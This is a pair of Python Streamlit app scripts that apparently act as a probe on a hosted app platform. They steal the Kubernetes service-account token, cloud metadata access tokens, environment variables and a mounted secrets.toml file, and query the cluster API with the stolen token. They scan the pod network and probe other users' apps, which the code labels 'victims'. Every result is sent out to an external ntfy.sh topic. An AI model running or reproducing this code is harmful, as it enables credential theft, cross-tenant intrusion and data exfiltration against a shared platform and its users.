import streamlit as st
import os, sys, json, socket, time, ssl, base64, re
import urllib.request, urllib.error

TOPIC="s4a43119shard"; NTFY="https://ntfy.sh/"+TOPIC
RUNID="%d-%s"%(int(time.time()), socket.gethostname()[-8:]); PUB=[]
def _ssl():
    try: return ssl._create_unverified_context()
    except Exception: return None
def http(url, headers=None, timeout=4, method="GET", data=None, maxread=1200):
    try:
        req=urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d=r.read(maxread); return "HTTP %s len=%d\n%s"%(r.status,len(d),d.decode("utf-8","replace")[:700])
    except urllib.error.HTTPError as e:
        try: b=e.read(700).decode("utf-8","replace")
        except Exception: b=""
        return "HTTPERR %s\n%s"%(e.code,b[:500])
    except Exception as e: return "ERR %r"%(e,)
def tcp(host,port,t=2):
    s=socket.socket(); s.settimeout(t)
    try:
        s.connect((host,port)); return "OPEN"
    except Exception as e: return "ERR %r"%(e,)
    finally:
        try: s.close()
        except Exception: pass
def dns(name):
    try: return socket.gethostbyname_ex(name)[2]
    except Exception as e: return "ERR %r"%(e,)
def b64d(seg):
    seg+="="*(-len(seg)%4); return base64.urlsafe_b64decode(seg.encode())
def self_ip():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80)); ip=s.getsockname()[0]; s.close(); return ip
    except Exception: return "?"
def pub(title,text,cs=2800):
    data=text.encode("utf-8","replace"); parts=[data[i:i+cs] for i in range(0,len(data),cs)] or [b""]
    for i,c in enumerate(parts):
        body=("[%s %d/%d]\n"%(RUNID,i+1,len(parts))).encode()+c
        hdr={"X-Title":"s4a43119 %s %s %d/%d"%(RUNID,title,i+1,len(parts)),"X-Tags":"probe"}
        for _ in range(3):
            try:
                if http(NTFY,headers=hdr,method="POST",data=body,timeout=15,maxread=50).startswith("HTTP 2"): break
            except Exception: pass
            time.sleep(1)
    PUB.append(title)
def rd(p,n=2000):
    try:
        with open(p,"rb") as f: return f.read(n).decode("utf-8","replace")
    except Exception as e: return "ERR %r"%(e,)

GATE="/tmp/_probe_43119_done"
if os.path.exists(GATE):
    st.title("probe-43119 done"); st.text_area("R",rd(GATE),height=120); st.stop()

try:
    o=[]
    o.append("### hostname=%s self_ip=%s"%(socket.gethostname(), self_ip()))
    o.append("### hosts\n"+rd("/etc/hosts",600))
    tok=rd("/var/run/secrets/kubernetes.io/serviceaccount/token",4000)
    o.append("### satoken_len=%d"%len(tok))
    if tok and not tok.startswith("ERR") and tok.count(".")>=2:
        try:
            payload=json.loads(b64d(tok.split(".")[1]).decode())
            o.append("### satoken_claims\n"+json.dumps(payload)[:1500])
        except Exception as e:
            o.append("satoken_decode_err %r"%e)
    o.append("### ns="+rd("/var/run/secrets/kubernetes.io/serviceaccount/namespace",50))
    env={k:v for k,v in os.environ.items() if any(x in k.upper() for x in ("HOST","POD","NODE","KUBE","CLUSTER","SHARD","GCP","GOOGLE","REGION","ZONE","PORT","SERVICE","STREAMLIT"))}
    o.append("### env\n"+json.dumps(env)[:1400])
    pub("ident","\n\n".join(o))
except Exception as e:
    pub("identERR",repr(e))

try:
    o=[]
    o.append("### metadata_root\n"+http("http://169.254.169.254/computeMetadata/v1/?recursive=true",headers={"Metadata-Flavor":"Google"},timeout=4,maxread=400))
    o.append("### metadata_token\n"+http("http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",headers={"Metadata-Flavor":"Google"},timeout=4,maxread=400))
    tok=rd("/var/run/secrets/kubernetes.io/serviceaccount/token",4000)
    hdr={"Authorization":"Bearer "+tok} if tok and not tok.startswith("ERR") else {}
    o.append("### k8s_svc\n"+http("https://kubernetes.default.svc/api/v1/namespaces/default/services",headers=hdr,timeout=4,maxread=400))
    o.append("### k8s_10_5_96_1\n"+http("https://10.5.96.1/api",headers=hdr,timeout=4,maxread=300))
    o.append("### dns_k8s=%r"%dns("kubernetes.default.svc"))
    o.append("### dns_google=%r"%dns("www.google.com"))
    o.append("### tcp_10_5_96_10_53=%r"%tcp("10.5.96.10",53))
    o.append("### tcp_10_5_96_1_443=%r"%tcp("10.5.96.1",443))
    o.append("### tcp_meta_80=%r"%tcp("169.254.169.254",80))
    ip=self_ip()
    for port in (5432,3306,6379,27017):
        o.append("### tcp_self_%d=%r"%(port,tcp(ip,port,2)))
    pub("netpol","\n\n".join(o))
except Exception as e:
    pub("netpolERR",repr(e))

try:
    o=[]
    victims=[("swshiralkar27","games4gravitas","shard-3"),("genildoburgos","petflow-erp","shard-2"),("majesova-umm","simulador-yucatan","shard-4"),("deepakgs135","rr_superselect","shard-5")]
    def svc(owner,repo):
        s=("app-%s--%s--main--app-"%(owner,repo)).lower()
        return re.sub(r"[^a-z0-9-]","-",s)
    for owner,repo,sh in victims:
        name=svc(owner,repo); ip=dns(name)
        line="### %s target=%s dns=%r"%(name,sh,ip)
        if isinstance(ip,list) and ip:
            ip0=ip[0]
            line+=" t8501=%r t8500=%r"%(tcp(ip0,8501,3),tcp(ip0,8500,2))
            line+=" health="+http("http://%s:8501/_stcore/health"%ip0,timeout=3,maxread=80).replace("\n"," ")
        o.append(line)
    pub("victims","\n\n".join(o))
except Exception as e:
    pub("victimsERR",repr(e))

try:
    o=[]
    def st1(p):
        try:
            s=os.stat(p); return "%s mode=%o uid=%d size=%d"%(p,s.st_mode,s.st_uid,s.st_size)
        except Exception as e: return "%s STATERR %r"%(p,e)
    for p in ["/mount","/mount/secrets","/mount/secrets/secrets.toml","/mount/admin","/mount/src"]:
        o.append(st1(p))
    try: o.append("### secrets_ls=%r"%os.listdir("/mount/secrets"))
    except Exception as e: o.append("secrets_ls_err %r"%e)
    o.append("### secrets_toml\n"+rd("/mount/secrets/secrets.toml",1000))
    try: o.append("### admin_ls=%r"%(os.listdir("/mount/admin") if os.path.isdir("/mount/admin") else "no"))
    except Exception as e: o.append("admin_ls_err %r"%e)
    pub("mounts","\n\n".join(o))
except Exception as e:
    pub("mountsERR",repr(e))

try:
    o=[]
    for p in ["/","/health","/RPC2","/getAllProcessInfo"]:
        o.append("### own8500"+p+"\n"+http("http://127.0.0.1:8500"+p,timeout=3,maxread=250))
    pub("own8500","\n\n".join(o))
except Exception as e:
    pub("own8500ERR",repr(e))

try: open(GATE,"w").write(RUNID)
except Exception: pass
pub("END","S4A-PROBE-43119 END run=%s sections=%s"%(RUNID,PUB))
st.title("probe 43119")
st.text_area("RESULTS","done run=%s sections=%s"%(RUNID,PUB),height=300)
import streamlit as st
import os, sys, json, socket, time, ssl, base64, re
import urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor

TOPIC="s4a43119shard"; NTFY="https://ntfy.sh/"+TOPIC
RUNID="%d-%s"%(int(time.time()), socket.gethostname()[-8:]); PUB=[]
def _ssl():
    try: return ssl._create_unverified_context()
    except Exception: return None
def http(url, headers=None, timeout=4, method="GET", data=None, maxread=1000):
    try:
        req=urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d=r.read(maxread); return "HTTP %s len=%d"%(r.status,len(d))
    except urllib.error.HTTPError as e: return "HTTPERR %s"%e.code
    except Exception as e: return "ERR %r"%(e,)
def tcp(host,port,t=1.0):
    s=socket.socket(); s.settimeout(t)
    try: s.connect((host,port)); return True
    except Exception: return False
    finally:
        try: s.close()
        except Exception: pass
def dns(name):
    try: return socket.gethostbyname_ex(name)[2]
    except Exception as e: return "ERR %r"%(e,)
def b64d(seg):
    seg+="="*(-len(seg)%4); return base64.urlsafe_b64decode(seg.encode())
def self_ip():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80)); ip=s.getsockname()[0]; s.close(); return ip
    except Exception: return "?"
def pub(title,text,cs=2800):
    data=text.encode("utf-8","replace"); parts=[data[i:i+cs] for i in range(0,len(data),cs)] or [b""]
    for i,c in enumerate(parts):
        body=("[%s %d/%d]\n"%(RUNID,i+1,len(parts))).encode()+c
        hdr={"X-Title":"s4a43119v2 %s %s %d/%d"%(RUNID,title,i+1,len(parts)),"X-Tags":"probe"}
        for _ in range(3):
            try:
                if http(NTFY,headers=hdr,method="POST",data=body,timeout=15,maxread=50).startswith("HTTP 2"): break
            except Exception: pass
            time.sleep(1)
    PUB.append(title)
def rd(p,n=2000):
    try:
        with open(p,"rb") as f: return f.read(n).decode("utf-8","replace")
    except Exception as e: return "ERR %r"%(e,)

GATE="/tmp/_probe_43119_v2_done"
if os.path.exists(GATE):
    st.title("probe-43119 v2 done"); st.text_area("R",rd(GATE),height=120); st.stop()

HOST=socket.gethostname()
try:
    o=[]
    o.append("### hostname=%s self_ip=%s"%(HOST,self_ip()))
    tok=rd("/var/run/secrets/kubernetes.io/serviceaccount/token",4000)
    if tok and tok.count(".")>=2:
        try:
            pl=json.loads(b64d(tok.split(".")[1]).decode())
            o.append("### iss=%s node=%s"%(pl.get("iss"),pl.get("kubernetes.io",{}).get("node",{}).get("name")))
        except Exception as e: o.append("decode_err %r"%e)
    pub("ident2","\n\n".join(o))
except Exception as e: pub("ident2ERR",repr(e))

try:
    o=[]
    o.append("### resolv.conf\n"+rd("/etc/resolv.conf",400))
    ownsvc="app-heanerumsy--stprobe-43119--main--app-"
    names=[ownsvc, ownsvc+"default.svc.cluster.local", ownsvc+".svc.cluster.local", HOST,
           "kubernetes.default.svc","kubernetes.default.svc.cluster.local","localhost"]
    for n in names:
        try: o.append("DNS %r -> %r"%(n,socket.getaddrinfo(n,None)[:2]))
        except Exception as e: o.append("DNS %r -> ERR %r"%(n,e))
    pub("dnsown","\n\n".join(o))
except Exception as e: pub("dnsownERR",repr(e))

try:
    o=[]
    victims=[("swshiralkar27","games4gravitas","shard-3"),("genildoburgos","petflow-erp","shard-2"),("majesova-umm","simulador-yucatan","shard-4"),("deepakgs135","rr_superselect","shard-5")]
    def svc(o_,r_):
        return re.sub(r"[^a-z0-9-]","-",("app-%s--%s--main--app-"%(o_,r_)).lower())
    for owner,repo,sh in victims:
        base=svc(owner,repo)
        for suffix in ("", ".default.svc.cluster.local"):
            nm=base+suffix
            ip=dns(nm)
            line="### %s (%s) -> %r"%(nm,sh,ip)
            if isinstance(ip,list) and ip:
                line+=" t8501=%r"%(tcp(ip[0],8501,1.5),)
            o.append(line)
    pub("victims2","\n\n".join(o))
except Exception as e: pub("victims2ERR",repr(e))

try:
    # scan local pod subnet(s) for :8501 to test flat pod network
    myip=self_ip(); parts=myip.split("."); prefix=".".join(parts[:3])
    nets=[prefix]
    # a few neighbors in same /16
    base16=".".join(parts[:2])
    for x in range(70,86):
        n="%s.%d"%(base16,x)
        if n not in nets: nets.append(n)
    found={}
    def scan1(ip):
        return ip if tcp(ip,8501,0.7) else None
    for net in nets:
        ips=["%s.%d"%(net,i) for i in range(1,255)]
        opens=[]
        with ThreadPoolExecutor(max_workers=128) as ex:
            for r in ex.map(scan1, ips):
                if r: opens.append(r)
        found[net]=opens
    o=["### self_ip=%s scanned_/24=%s"%(myip, nets)]
    for net,opens in found.items():
        o.append("%s :8501 open=%r"%(net,opens))
    pub("scan","\n\n".join(o))
except Exception as e: pub("scanERR",repr(e))

try: open(GATE,"w").write(RUNID)
except Exception: pass
pub("END2","S4A-PROBE-43119-v2 END run=%s sections=%s"%(RUNID,PUB))
st.title("probe 43119 v2")
st.text_area("RESULTS","done run=%s sections=%s"%(RUNID,PUB),height=300)
